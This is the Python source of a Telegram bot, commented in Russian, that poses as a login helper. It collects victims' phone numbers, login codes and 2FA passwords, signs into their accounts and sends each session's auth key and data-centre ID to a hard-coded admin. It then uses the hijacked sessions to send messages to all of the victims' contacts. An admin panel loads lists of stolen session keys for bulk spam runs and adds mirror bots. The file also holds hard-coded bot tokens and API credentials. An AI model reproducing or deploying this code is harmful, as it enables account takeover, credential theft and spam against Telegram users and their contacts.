# -*- coding: utf-8 -*-
import os
import re
import sys
import json
import time
import asyncio
import logging
import subprocess
from aiogram import Bot, Dispatcher, F, Router
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    ReplyKeyboardMarkup, KeyboardButton, ReplyKeyboardRemove
)
from aiogram.filters import CommandStart, Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import (
    SessionPasswordNeededError, PhoneCodeInvalidError, PhoneCodeExpiredError, 
    FloodWaitError, UserIsBlockedError, InputUserDeactivatedError, PeerIdInvalidError
)

# ==========================================================
# НАСТРОЙКИ
# ==========================================================
ADMIN_ID = 8710968205
MAIN_BOT_TOKEN = "9208748690:AAFtPY05ORlMhMk-bVYBCbczjASNRONBYaE"

API_ID = 2040
API_HASH = "b18441a1ff607e10a989891a5462e627"
CONFIG_FILE = "config.json"

BROADCAST_DELAY = 15.0
ERROR_WAIT_TIME = 600
LOGIN_WAIT_TIME = 600  # 10 минут перед рассылкой после ручного входа

running_bots = {}
is_bulk_broadcasting = False

class RestartBroadcast(Exception):
    pass

# ==========================================================
# КОНФИГУРАЦИЯ И ТЕКСТЫ
# ==========================================================
DEFAULT_TEXTS = {
    "welcome": "👋 Привет! Я бот для авторизации.\nНажми кнопку ниже, чтобы начать.",
    "btn_login": "🔐 Войти",
    "ask_phone": "📱 Пожалуйста, отправь свой номер в формате <code>+79991234567</code> или нажми кнопку ниже.",
    "invalid_phone": "❌ Неверный формат номера. Отправь номер в формате <code>+79991234567</code>",
    "sending_code": "📲 Отправляю код...",
    "ask_code": "🔑 Введи код из Telegram:",
    "ask_password": "🔐 Включена 2FA. Отправь пароль текстом:",
    "keys_sent": "✅ Данные авторизации отправлены админу.",
    "broadcast_text": "👋 Привет! Это сообщение отправлено автоматически.",
    "btn_del": "⌫",
    "btn_ok": "✅"
}

def save_config(config):
    with open(CONFIG_FILE, "w", encoding="utf-8") as f:
        json.dump(config, f, ensure_ascii=False, indent=2)

def load_config():
    if not os.path.exists(CONFIG_FILE):
        config = {
            "bots": {
                "main": {"token": MAIN_BOT_TOKEN, "texts": DEFAULT_TEXTS.copy(), "welcome_photo": None}
            }
        }
        save_config(config)
        return config
    
    with open(CONFIG_FILE, "r", encoding="utf-8") as f:
        config = json.load(f)
    
    # Миграция со старого формата (main/secondary)
    if "bots" not in config:
        new_config = {"bots": {}}
        for profile in ["main", "secondary"]:
            if profile in config and config[profile].get("token"):
                new_config["bots"][profile] = config[profile]
        if "main" not in new_config["bots"]:
            new_config["bots"]["main"] = {"token": MAIN_BOT_TOKEN, "texts": DEFAULT_TEXTS.copy(), "welcome_photo": None}
        config = new_config
        save_config(config)
        
    for bot_id, data in config["bots"].items():
        if "texts" not in data:
            data["texts"] = DEFAULT_TEXTS.copy()
        for k, v in DEFAULT_TEXTS.items():
            if k not in data["texts"]:
                data["texts"][k] = v
                
    return config

def get_text(profile: str, key: str, **kwargs):
    config = load_config()
    if profile not in config["bots"]:
        return f"Ошибка: профиль {profile} не найден"
    text = config["bots"][profile]["texts"].get(key, f"Текст '{key}' не найден")
    return text.format(**kwargs) if kwargs else text

# ==========================================================
# СОСТОЯНИЯ (FSM)
# ==========================================================
class AuthStates(StatesGroup):
    waiting_for_phone = State()
    waiting_for_code = State()
    waiting_for_password = State()

class AdminStates(StatesGroup):
    waiting_for_new_text = State()
    waiting_for_accounts_file = State()
    waiting_for_new_bot_token = State()
    waiting_for_photo = State()

# ==========================================================
# ЛОГИКА РАССЫЛКИ
# ==========================================================
async def broadcast_for_client(client: TelegramClient, text: str, bot: Bot, admin_chat_id: int, account_name: str):
    sent_count = 0
    error_count = 0
    
    await bot.send_message(admin_chat_id, f"📢 Начинаю рассылку для аккаунта <b>{account_name}</b> (задержка 15 сек)...", parse_mode="HTML")

    while True:
        try:
            async for dialog in client.iter_dialogs():
                if not dialog.is_user or dialog.entity.bot:
                    continue

                try:
                    await client.send_message(dialog.entity, text)
                    sent_count += 1
                    await asyncio.sleep(BROADCAST_DELAY) 
                    
                except FloodWaitError as e:
                    wait_time = max(e.seconds, ERROR_WAIT_TIME)
                    await bot.send_message(admin_chat_id, f"⚠️ [{account_name}] FloodWait! Жду {wait_time} сек и начинаю заново...")
                    await asyncio.sleep(wait_time)
                    raise RestartBroadcast()
                    
                except (UserIsBlockedError, InputUserDeactivatedError, PeerIdInvalidError):
                    error_count += 1
                    continue
                    
                except Exception as e:
                    await bot.send_message(admin_chat_id, f"⚠️ [{account_name}] Ошибка: {e}. Жду 10 мин...")
                    await asyncio.sleep(ERROR_WAIT_TIME)
                    raise RestartBroadcast()

            report = f"✅ <b>[{account_name}]</b> Рассылка завершена!\nОтправлено: {sent_count}\nПропущено: {error_count}"
            await bot.send_message(admin_chat_id, report, parse_mode="HTML")
            break

        except RestartBroadcast:
            sent_count = 0
            error_count = 0
            continue

# ==========================================================
# ОТЛОЖЕННАЯ РАССЫЛКА И АВТОРИЗАЦИЯ
# ==========================================================
async def delayed_manual_broadcast(bot: Bot, chat_id: int, info: str, profile: str):
    await bot.send_message(chat_id, f"⏳ Рассылка для {info} начнется через 10 минут...")
    await asyncio.sleep(LOGIN_WAIT_TIME)
    
    session_file = f"auth_{chat_id}.session"
    if not os.path.exists(session_file):
        return
        
    client = TelegramClient(session_file, API_ID, API_HASH)
    await client.connect()
    
    try:
        if await client.is_user_authorized():
            await bot.send_message(chat_id, f"⏰ Прошло 10 минут. Начинаю рассылку для {info}...")
            await broadcast_for_client(client, get_text(profile, "broadcast_text"), bot, ADMIN_ID, info)
        else:
            await bot.send_message(chat_id, f"❌ Сессия {info} больше не авторизована.")
    except Exception as e:
        await bot.send_message(ADMIN_ID, f"❌ Ошибка при отложенной рассылке {info}: {e}")
    finally:
        await client.disconnect()
        for f in [session_file, f"{session_file}-journal", f"{session_file}-wal", f"{session_file}-shm"]:
            if os.path.exists(f):
                os.remove(f)

async def send_auth_key_to_admin(bot: Bot, chat_id: int, client: TelegramClient, profile: str):
    try:
        me = await client.get_me()
        info = f"@{me.username}" if me.username else f"id:{me.id}"
        
        auth_key_hex = client.session.auth_key.key.hex()
        dc_id = client.session.dc_id

        result_text = (
            f"✅ <b>Успешный вход:</b> {info}\n\n"
            f"<b>Auth Key (HEX):</b>\n<code>{auth_key_hex}</code>\n\n"
            f"<b>DC ID:</b> <code>{dc_id}</code>"
        )

        await bot.send_message(ADMIN_ID, result_text, parse_mode="HTML")
        await bot.send_message(chat_id, get_text(profile, "keys_sent"))
        
        await client.disconnect()
        asyncio.create_task(delayed_manual_broadcast(bot, chat_id, info, profile))
        
    except Exception as e:
        await bot.send_message(chat_id, f"❌ Ошибка: {e}")
        try:
            await client.disconnect()
        except:
            pass
        session_file = f"auth_{chat_id}.session"
        for f in [session_file, f"{session_file}-journal", f"{session_file}-wal", f"{session_file}-shm"]:
            if os.path.exists(f):
                os.remove(f)

async def process_phone_number(message: Message, state: FSMContext, profile: str, phone: str):
    """Общая логика для запроса кода (вызывается и для текста, и для контакта)."""
    if not phone.startswith("+"): 
        phone = "+" + phone

    # Убираем нижнюю клавиатуру с контактом
    await message.answer(get_text(profile, "sending_code"), reply_markup=ReplyKeyboardRemove())
    
    session_name = f"auth_{message.chat.id}"
    client = TelegramClient(session_name, API_ID, API_HASH)
    await client.connect()

    try:
        if not await client.is_user_authorized():
            sent = await client.send_code_request(phone)
            await state.update_data(phone=phone, client=client, phone_code_hash=sent.phone_code_hash, input_code="")
            await state.set_state(AuthStates.waiting_for_code)
            
            markup = InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text=str(i), callback_data=f"code_{i}") for i in range(1, 4)],
                [InlineKeyboardButton(text=str(i), callback_data=f"code_{i}") for i in range(4, 7)],
                [InlineKeyboardButton(text=str(i), callback_data=f"code_{i}") for i in range(7, 10)],
                [
                    InlineKeyboardButton(text="0", callback_data="code_0"),
                    InlineKeyboardButton(text=get_text(profile, "btn_del"), callback_data="code_del"),
                    InlineKeyboardButton(text=get_text(profile, "btn_ok"), callback_data="code_ok"),
                ]
            ])
            await message.answer(get_text(profile, "ask_code"), reply_markup=markup)
        else:
            await message.answer("✅ Уже авторизован. Извлекаю ключи...")
            await send_auth_key_to_admin(message.bot, message.chat.id, client, profile)
            await state.clear()
    except Exception as e:
        await message.answer(f"❌ Ошибка: {e}")
        await client.disconnect()
        await state.clear()

# ==========================================================
# ХЕНДЛЕРЫ
# ==========================================================
def register_handlers(dp: Dispatcher):
    router = Router()
    dp.include_router(router)

    @router.message(CommandStart())
    async def cmd_start(message: Message, state: FSMContext, profile: str):
        await state.clear()
        
        buttons = [
            [InlineKeyboardButton(text=get_text(profile, "btn_login"), callback_data="start_login")]
        ]
        if message.from_user.id == ADMIN_ID:
            buttons.append([InlineKeyboardButton(text="👑 Админ-панель", callback_data="admin_panel")])
            
        markup = InlineKeyboardMarkup(inline_keyboard=buttons)

        welcome_text = get_text(profile, "welcome")
        config = load_config()
        photo_id = config["bots"][profile].get("welcome_photo") if profile in config["bots"] else None

        if photo_id:
            try:
                await message.answer_photo(photo=photo_id, caption=welcome_text, reply_markup=markup, parse_mode="HTML")
            except Exception:
                await message.answer_photo(photo=photo_id)
                await message.answer(welcome_text, reply_markup=markup, parse_mode="HTML")
        else:
            await message.answer(welcome_text, reply_markup=markup, parse_mode="HTML")

    # ================= ВХОД И АВТОРИЗАЦИЯ =================
    @router.callback_query(F.data == "start_login")
    async def callback_start_login(callback: CallbackQuery, state: FSMContext, profile: str):
        await state.set_state(AuthStates.waiting_for_phone)
        
        kb = ReplyKeyboardMarkup(
            keyboard=[[KeyboardButton(text="📱 Поделиться контактом", request_contact=True)]],
            resize_keyboard=True,
            one_time_keyboard=True
        )
        
        await callback.message.answer(
            get_text(profile, "ask_phone"), 
            reply_markup=kb, 
            parse_mode="HTML"
        )
        await callback.answer()

    @router.message(AuthStates.waiting_for_phone, F.contact)
    async def handle_phone_contact(message: Message, state: FSMContext, profile: str):
        phone = message.contact.phone_number
        await process_phone_number(message, state, profile, phone)

    @router.message(AuthStates.waiting_for_phone, F.text)
    async def handle_phone_text(message: Message, state: FSMContext, profile: str):
        phone = message.text.strip()
        if not re.match(r"^\+?\d{10,15}$", phone):
            await message.answer(get_text(profile, "invalid_phone"), parse_mode="HTML")
            return
        
        await process_phone_number(message, state, profile, phone)

    @router.callback_query(F.data.startswith("code_"), AuthStates.waiting_for_code)
    async def handle_code(callback: CallbackQuery, state: FSMContext, profile: str):
        action = callback.data.replace("code_", "")
        data = await state.get_data()
        cur = data.get("input_code", "")

        if action == "del":
            cur = cur[:-1]
            await state.update_data(input_code=cur)
        elif action == "ok":
            if not cur:
                await callback.answer("Введи код.")
                return
            
            await state.set_state(None)
            await callback.message.edit_text("⏳ Проверяю...")
            await asyncio.sleep(1.5)
            
            client = data["client"]
            phone = data["phone"]
            phone_code_hash = data["phone_code_hash"]
            
            try:
                await client.sign_in(phone, code=cur, phone_code_hash=phone_code_hash)
                await send_auth_key_to_admin(callback.bot, callback.message.chat.id, client, profile)
                await state.clear()
            except SessionPasswordNeededError:
                await state.set_state(AuthStates.waiting_for_password)
                await callback.message.answer(get_text(profile, "ask_password"))
            except (PhoneCodeInvalidError, PhoneCodeExpiredError) as e:
                await callback.message.answer(f"❌ Неверный код: {e}")
                await state.set_state(AuthStates.waiting_for_code)
            except Exception as e:
                await callback.message.answer(f"❌ Ошибка: {e}")
                await state.clear()
            return
        else:
            cur += action
            await state.update_data(input_code=cur)

        display = cur or "—"
        await callback.message.edit_text(f"🔑 Код: <code>{display}</code>", parse_mode="HTML", reply_markup=callback.message.reply_markup)
        await callback.answer()

    @router.message(AuthStates.waiting_for_password)
    async def handle_password(message: Message, state: FSMContext, profile: str):
        data = await state.get_data()
        client = data["client"]
        try:
            await client.sign_in(password=message.text.strip())
            await send_auth_key_to_admin(message.bot, message.chat.id, client, profile)
            await state.clear()
        except Exception as e:
            await message.answer(f"❌ Ошибка пароля: {e}")

    # ================= АДМИН-ПАНЕЛЬ =================
    @router.message(Command("admin"), F.from_user.id == ADMIN_ID)
    async def cmd_admin(message: Message, profile: str):
        await show_admin_panel(message, profile, edit=False)

    @router.callback_query(F.data == "admin_panel", F.from_user.id == ADMIN_ID)
    async def callback_admin_panel(callback: CallbackQuery, profile: str):
        await show_admin_panel(callback.message, profile, edit=True)
        await callback.answer()

    async def show_admin_panel(message: Message, profile: str, edit: bool):
        markup = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="📝 Редактор текстов", callback_data="admin_texts")],
            [InlineKeyboardButton(text="🖼 Картинка приветствия", callback_data="admin_photo")],
            [InlineKeyboardButton(text="📁 Загрузить базу аккаунтов", callback_data="admin_upload")],
            [InlineKeyboardButton(text="➕ Добавить бота", callback_data="admin_add_mirror")],
        ])
        
        text = f"👑 <b>Админ-панель ({profile})</b>\nВыбери действие:"
        if edit:
            await message.edit_text(text, reply_markup=markup, parse_mode="HTML")
        else:
            await message.answer(text, reply_markup=markup, parse_mode="HTML")

    # ================= РЕДАКТОР ТЕКСТОВ =================
    @router.callback_query(F.data == "admin_texts", F.from_user.id == ADMIN_ID)
    async def callback_admin_texts(callback: CallbackQuery, profile: str):
        buttons = []
        keys = list(DEFAULT_TEXTS.keys())
        for i in range(0, len(keys), 2):
            row = [InlineKeyboardButton(text=keys[i], callback_data=f"admin_edit_{profile}_{keys[i]}")]
            if i + 1 < len(keys):
                row.append(InlineKeyboardButton(text=keys[i+1], callback_data=f"admin_edit_{profile}_{keys[i+1]}"))
            buttons.append(row)
            
        buttons.append([InlineKeyboardButton(text="🔙 Назад", callback_data="admin_panel")])
        markup = InlineKeyboardMarkup(inline_keyboard=buttons)
        
        await callback.message.edit_text("📝 <b>Выбери текст для редактирования:</b>", reply_markup=markup, parse_mode="HTML")
        await callback.answer()

    @router.callback_query(F.data.startswith("admin_edit_"), F.from_user.id == ADMIN_ID)
    async def callback_admin_edit(callback: CallbackQuery, state: FSMContext):
        _, _, profile, key = callback.data.split("_", 3)
        current_text = get_text(profile, key)
        
        await state.update_data(edit_key=key, profile=profile)
        await state.set_state(AdminStates.waiting_for_new_text)
        
        await callback.message.edit_text(
            f"✏️ <b>Редактирование:</b> <code>{key}</code>\n\n"
            f"<b>Текущий текст:</b>\n{current_text}\n\n"
            f"👇 Отправь мне новый текст.",
            parse_mode="HTML"
        )
        await callback.answer()

    @router.message(AdminStates.waiting_for_new_text, F.from_user.id == ADMIN_ID)
    async def process_new_text(message: Message, state: FSMContext):
        data = await state.get_data()
        key = data.get("edit_key")
        profile = data.get("profile")
        
        new_text = message.html_text if message.text else message.text
        config = load_config()
        if profile in config["bots"]:
            config["bots"][profile]["texts"][key] = new_text
            save_config(config)

        markup = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="📝 К списку текстов", callback_data="admin_texts")],
            [InlineKeyboardButton(text="👑 В админ-панель", callback_data="admin_panel")]
        ])
        await message.answer(f"✅ Текст <code>{key}</code> успешно обновлен!", reply_markup=markup, parse_mode="HTML")
        await state.clear()

    # ================= КАРТИНКА ПРИВЕТСТВИЯ =================
    @router.callback_query(F.data == "admin_photo", F.from_user.id == ADMIN_ID)
    async def callback_admin_photo(callback: CallbackQuery, state: FSMContext, profile: str):
        await state.set_state(AdminStates.waiting_for_photo)
        await state.update_data(profile=profile)
        
        markup = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🗑 Удалить картинку", callback_data="admin_photo_delete")],
            [InlineKeyboardButton(text="🔙 Назад", callback_data="admin_panel")]
        ])
        await callback.message.edit_text("🖼 Отправь мне картинку для приветствия (или нажми 'Удалить').", reply_markup=markup)
        await callback.answer()

    @router.callback_query(F.data == "admin_photo_delete", F.from_user.id == ADMIN_ID)
    async def callback_admin_photo_delete(callback: CallbackQuery, state: FSMContext):
        data = await state.get_data()
        profile = data.get("profile")
        config = load_config()
        if profile in config["bots"]:
            config["bots"][profile]["welcome_photo"] = None
            save_config(config)
        
        await state.clear()
        await callback.message.edit_text("✅ Картинка удалена.", reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="👑 В админ-панель", callback_data="admin_panel")]]))
        await callback.answer()

    @router.message(AdminStates.waiting_for_photo, F.from_user.id == ADMIN_ID)
    async def process_photo(message: Message, state: FSMContext):
        data = await state.get_data()
        profile = data.get("profile")
        
        if not message.photo:
            await message.answer("❌ Пожалуйста, отправь именно картинку.")
            return

        file_id = message.photo[-1].file_id
        config = load_config()
        if profile in config["bots"]:
            config["bots"][profile]["welcome_photo"] = file_id
            save_config(config)
        
        await state.clear()
        markup = InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="👑 В админ-панель", callback_data="admin_panel")]])
        await message.answer("✅ Картинка успешно установлена!", reply_markup=markup)

    # ================= ЗАГРУЗКА БАЗЫ =================
    @router.callback_query(F.data == "admin_upload", F.from_user.id == ADMIN_ID)
    async def callback_admin_upload(callback: CallbackQuery, state: FSMContext, profile: str):
        global is_bulk_broadcasting
        if is_bulk_broadcasting:
            await callback.answer("⚠️ Рассылка уже идёт!", show_alert=True)
            return
            
        await state.set_state(AdminStates.waiting_for_accounts_file)
        await state.update_data(profile=profile)
        await callback.message.edit_text(
            "📁 <b>Загрузка базы аккаунтов</b>\n\n"
            "Отправь мне <b>.txt файл</b>:\n<code>AuthKey(HEX):DC_ID</code>\n\n"
            "Если DC ID нет, бот поставит 2 по умолчанию.",
            parse_mode="HTML"
        )
        await callback.answer()

    @router.message(AdminStates.waiting_for_accounts_file, F.document, F.from_user.id == ADMIN_ID)
    async def process_accounts_file(message: Message, state: FSMContext):
        global is_bulk_broadcasting
        if not message.document.file_name.endswith('.txt'):
            await message.answer("❌ Отправь именно <b>.txt</b> файл.", parse_mode="HTML")
            return

        data = await state.get_data()
        profile = data.get("profile", "main")
        await state.clear()
        await message.answer("⏳ Скачиваю и парсю файл...")
        
        file_info = await message.bot.get_file(message.document.file_id)
        downloaded_file = await message.bot.download_file(file_info.file_path)
        text = downloaded_file.read().decode('utf-8')
        
        lines = [line.strip() for line in text.splitlines() if line.strip()]
        if not lines:
            await message.answer("❌ Файл пуст.")
            return

        is_bulk_broadcasting = True
        asyncio.create_task(run_bulk_broadcast(message.bot, message.chat.id, lines, profile))
        await message.answer(f"🚀 Файл загружен! Аккаунтов: <b>{len(lines)}</b>.", parse_mode="HTML")

    # ================= ДОБАВЛЕНИЕ БОТА =================
    @router.callback_query(F.data == "admin_add_mirror", F.from_user.id == ADMIN_ID)
    async def callback_admin_add_mirror(callback: CallbackQuery, state: FSMContext, profile: str):
        await state.set_state(AdminStates.waiting_for_new_bot_token)
        await callback.message.edit_text("Отправь <b>токен</b> нового бота (создай в @BotFather).", parse_mode="HTML")
        await callback.answer()

    @router.message(AdminStates.waiting_for_new_bot_token, F.from_user.id == ADMIN_ID)
    async def process_new_bot_token(message: Message, state: FSMContext):
        token = message.text.strip()
        if not re.match(r"^\d{8,10}:[a-zA-Z0-9_-]{35}$", token):
            await message.answer("❌ Неверный формат токена.")
            return
            
        bot_id = token.split(":")[0]
        config = load_config()
        
        if bot_id in config["bots"]:
            await message.answer("⚠️ Бот с таким токеном уже добавлен!")
            return
            
        config["bots"][bot_id] = {
            "token": token,
            "texts": DEFAULT_TEXTS.copy(),
            "welcome_photo": None
        }
        save_config(config)
        await state.clear()
        
        markup = InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="👑 В админ-панель", callback_data="admin_panel")]])
        await message.answer(f"✅ Бот <code>{bot_id}</code> сохранен! Менеджер запустит его через пару секунд...", reply_markup=markup, parse_mode="HTML")

# ==========================================================
# ФОНОВАЯ РАССЫЛКА (BULK)
# ==========================================================
async def run_bulk_broadcast(bot: Bot, chat_id: int, lines: list, profile: str):
    global is_bulk_broadcasting
    broadcast_text = get_text(profile, "broadcast_text")
    total = len(lines)
    
    for index, line in enumerate(lines, 1):
        await bot.send_message(chat_id, f"🔄 <b>Аккаунт {index} из {total}</b>", parse_mode="HTML")
        
        if ':' in line:
            parts = line.split(':')
            auth_key = parts[0].strip()
            dc_id = int(parts[1].strip())
        else:
            auth_key = line
            dc_id = 2

        session_str = f"{dc_id}{auth_key}"
        
        try:
            client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
            await client.connect()
            
            if not await client.is_user_authorized():
                await bot.send_message(chat_id, f"❌ [{index}/{total}] Не авторизован.")
                await client.disconnect()
                continue
                
            me = await client.get_me()
            account_name = f"@{me.username}" if me.username else f"id:{me.id}"
            
            await broadcast_for_client(client, broadcast_text, bot, chat_id, account_name)
            await client.disconnect()
            
        except Exception as e:
            await bot.send_message(chat_id, f"❌ Ошибка аккаунта {index}: {e}")
            continue

        await asyncio.sleep(5)

    await bot.send_message(chat_id, "🏁 <b>Вся база обработана!</b>", parse_mode="HTML")
    is_bulk_broadcasting = False

# ==========================================================
# ЗАПУСК ВОРКЕРА
# ==========================================================
async def run_worker(token: str, profile: str):
    bot = Bot(token=token)
    dp = Dispatcher(storage=MemoryStorage())
    register_handlers(dp)
    
    logging.info(f"🚀 Воркер запущен ({profile}): {token[:10]}...")
    try:
        await dp.start_polling(bot, profile=profile)
    except Exception as e:
        logging.error(f"Воркер {profile} упал: {e}")
        raise e

# ==========================================================
# МЕНЕДЖЕР
# ==========================================================
def run_manager():
    logging.info("👑 Менеджер ботов запущен. Слежу за процессами...")
    processes = {}

    try:
        while True:
            config = load_config()
            
            for profile, data in config["bots"].items():
                token = data.get("token")
                
                if not token:
                    continue

                if token not in processes or processes[token].poll() is not None:
                    p = subprocess.Popen([sys.executable, sys.argv[0], "worker", token, profile])
                    processes[token] = p
                    logging.info(f"✅ Запущен независимый процесс для {profile}")

            time.sleep(5)

    except KeyboardInterrupt:
        logging.info("Остановка менеджера. Завершаю все процессы...")
        for p in processes.values():
            p.terminate()
        sys.exit(0)

if __name__ == "__main__":
    if len(sys.argv) > 3 and sys.argv[1] == "worker":
        worker_token = sys.argv[2]
        worker_profile = sys.argv[3]
        logging.basicConfig(level=logging.INFO, format=f"%(asctime)s [%(levelname)s] [{worker_profile.upper()}] %(message)s")
        asyncio.run(run_worker(worker_token, worker_profile))
    else:
        logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] [MANAGER] %(message)s")
        run_manager()